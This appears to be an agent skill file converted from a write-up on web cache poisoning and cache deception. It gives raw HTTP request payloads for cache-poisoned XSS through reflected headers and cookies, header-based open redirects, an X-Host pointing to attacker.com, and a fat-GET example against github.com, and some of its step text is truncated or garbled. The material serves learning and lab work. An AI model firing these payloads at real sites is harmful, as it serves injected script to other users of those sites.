---
id: challenge-cache-poisoning-and-cache-deception-068bc9
name: Cache Poisoning and Cache Deception
description: What is the difference between web cache poisoning and web cache deception? In web cache poisoning, the attacker causes the application to store some malicious content in the cache, and this content is served from the cache to other application users. In web cache deception, the attacker causes the application to store some sensitive content belonging to another user in the cache, and the attacker then retrieves this content from the cache.
category: web
triggers: [cache poisoning and cache deception, xss, unknown, cache, poisoning, deception]
tools: [ffuf, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-2cb57ae2b265
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Cache Poisoning and Cache Deception

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-2cb57ae2b265.json` (`TECH-794148EC0606B8EA`)
**Source validation:** `imported`

## When to use

- Cache Poisoning and Cache Deception
- xss
- Unknown

## Steps

### 1. Discovery: Identify and evaluate unkeyed inputs

You could use Param Miner to brute-force parameters and headers that may be changing the response of the page. For example, a page may be using the header X-Forwarded-For to indicate the client to load the script from there: Documented artifact: /resources/js/tracking.js">

### 2. Easiest example

A header like X-Forwarded-For is being reflected in the response unsanitized.\ You can send a basic XSS payload and poison the cache so everybody that accesses the page will be XSSed: _Note that this will poison a request to /en?region=uk not to /en_ Documented artifact: GET /en?region=uk HTTP/1.1 Host: innocent-website.com X-Forwarded-Host: a.">alert(1)"

### 3. Using web cache poisoning to exploit cookie-handling vulnerabilities

Cookies could also be reflected on the response of a page. If you can abuse it to cause an XSS for example, you could be able to exploit XSS in several clients that load the malicious cache response. Note that if the vulnerable cookie is very used by the users, regular requests will be cleaning the cache. Documented artifact: GET / HTTP/1.1 Host: vulnerable.com Cookie: session=VftzO7ZtiBj5zNLRAuFpXpSQLjS4lBmU; fehost=asd"%2balert(1)%2b"

### 4. Using multiple headers to exploit web cache poisoning vulnerabilities

Sometimes you will need to exploit several unkeyed inputs to be able to abuse a cache. For example, you may find an Open redirect if you set X-Forwarded-Host to a domain controlled by you and X-Forwarded-Scheme to http.If the server is forwarding all the HTTP requests to HTTPS and using the header X-Forwarded-Scheme as the domain name for the redirect. You can control where the page is pointed by the redirect. Documented artifact: GET /resources/js/tracking.js HTTP/1.1 Host: acc11fe01f16f89c80556c2b0056002e.web-security-academy.net X-Forwarded-Host: ac8e1f8f1fb1f8cb80586c1d01d500d3.web-security-academy.net/ X-Forwarded-Scheme: http

### 5. Exploiting with limited `Vary`header

If you found that the X-Host header is being used as domain name to load a JS resource but the Vary header in the response is indicating User-Agent. Then, you need to find a way to exfiltrate the User-Agent of the victim and poison the cache using that user agent: Documented artifact: GET / HTTP/1.1 Host: vulnerbale.net User-Agent: THE SPECIAL USER-AGENT OF THE VICTIM X-Host: attacker.com

### 6. Fat Get

Send a GET request with the request in the URL and in the body. If the web server uses the one from the body but the cache server caches the one from the URL, anyone accessing that URL will actually use the parameter from the body. Like the vuln James Kettle found at the Github website: There it a portswigger lab about this: https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-fat-get Documented artifact: GET /contact/report-abuse?report=albinowax HTTP/1.1 Host: github.com Content-Type: application/x-www-form-urlencoded Content-Length: 22 report=innocent-victim

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
